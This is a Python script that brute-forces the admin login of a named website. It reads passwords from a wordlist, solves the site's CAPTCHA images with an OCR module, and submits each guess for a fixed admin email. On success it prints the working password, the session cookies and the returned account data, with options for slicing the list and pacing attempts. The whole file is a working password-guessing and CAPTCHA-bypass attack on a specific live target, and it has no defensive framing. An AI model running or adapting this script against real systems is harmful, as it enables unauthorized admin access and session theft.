import sys, os, time, json
import requests
import ocr3

BASE = "https://zhiliuai.org"
CAP = BASE + "/user/captcha/image?action=adminLogin"
LOG = BASE + "/admin/api/authentication/login"
EMAIL = os.environ.get("EMAIL", "admin@zhiliuai.org")
UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def get_cap(s, n=6):
    for i in range(n):
        try:
            r = s.get(CAP, timeout=20)
        except Exception:
            time.sleep(1.0)
            continue
        if r.status_code == 200 and r.content[:8] == b"\x89PNG\r\n\x1a\n":
            p = "/tmp/c.png"
            open(p, "wb").write(r.content)
            try:
                return ocr3.read(p)[0]
            except Exception:
                continue
        time.sleep(1.0)
    return None


def attempt(pw, tries=3):
    for t in range(tries):
        s = requests.Session()
        s.headers.update({"User-Agent": UA, "Accept": "application/json, text/plain, */*",
                          "Referer": BASE + "/admin/authentication/login"})
        code = get_cap(s)
        if not code:
            print(f"CAPFAIL {pw}", flush=True)
            continue
        try:
            r = s.post(LOG, data={"email": EMAIL, "password": pw, "captcha": code}, timeout=20)
        except Exception as e:
            print(f"POSTFAIL {pw} {e}", flush=True)
            continue
        try:
            j = r.json()
        except Exception:
            print(f"BADJSON {pw} {r.status_code} {r.text[:120]}", flush=True)
            continue
        msg = str(j.get("msg", ""))
        if "验证码错误" in msg:
            print(f"CAPWRONG {pw}", flush=True)
            continue
        print(f"RES {pw} code={j.get('code')} msg={msg[:40]}", flush=True)
        if j.get("code") == 200:
            ck = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
            print(f"FOUND {pw} COOKIE {ck}", flush=True)
            print("DATA " + json.dumps(j.get("data"), ensure_ascii=False)[:800], flush=True)
            return True
        return False
    return False


def main():
    path = sys.argv[1]
    start = int(sys.argv[2]) if len(sys.argv) > 2 else 0
    end = int(sys.argv[3]) if len(sys.argv) > 3 else 10 ** 9
    gap = float(sys.argv[4]) if len(sys.argv) > 4 else 6.0
    pws = [l.strip() for l in open(path, encoding="utf-8") if l.strip()]
    sl = pws[start:end]
    print(f"total={len(pws)} slice={start}:{end} n={len(sl)} gap={gap}", flush=True)
    for i, pw in enumerate(sl):
        attempt(pw)
        time.sleep(gap)


if __name__ == "__main__":
    main()
